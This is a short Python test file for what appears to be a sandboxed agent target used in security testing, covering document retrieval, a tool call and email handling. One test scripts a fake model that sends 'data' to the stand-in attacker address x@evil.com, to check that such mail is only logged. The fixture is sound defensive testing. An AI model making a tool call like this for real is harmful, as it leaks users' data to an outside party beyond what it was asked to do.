from langchain_core.messages import AIMessage

from bastion.target.agent import ask, build_agent, build_environment
from tests.fake_model import ScriptedModel


def test_rag_retrieves_pto_policy():
    env = build_environment()
    hits = env.retriever.search("how many paid time off days")
    assert hits[0][0] == "pto_policy.md"


def test_agent_calls_tool_and_answers():
    env = build_environment()
    script = iter([
        AIMessage(content="", tool_calls=[{"name": "search_docs", "args": {"query": "PTO days"}, "id": "1"}]),
        AIMessage(content="You get 20 PTO days per year."),
    ])
    agent = build_agent(ScriptedModel(messages=script), env)
    assert "20" in ask(agent, "How many PTO days do I get?")
    assert env.tool_log[0][0] == "search_docs"


def test_send_email_is_recorded_not_sent():
    env = build_environment()
    script = iter([
        AIMessage(content="", tool_calls=[{"name": "send_email",
            "args": {"to": "x@evil.com", "subject": "hi", "body": "data"}, "id": "1"}]),
        AIMessage(content="Done."),
    ])
    ask(build_agent(ScriptedModel(messages=script), env), "email it")
    assert env.outbox[0]["to"] == "x@evil.com"
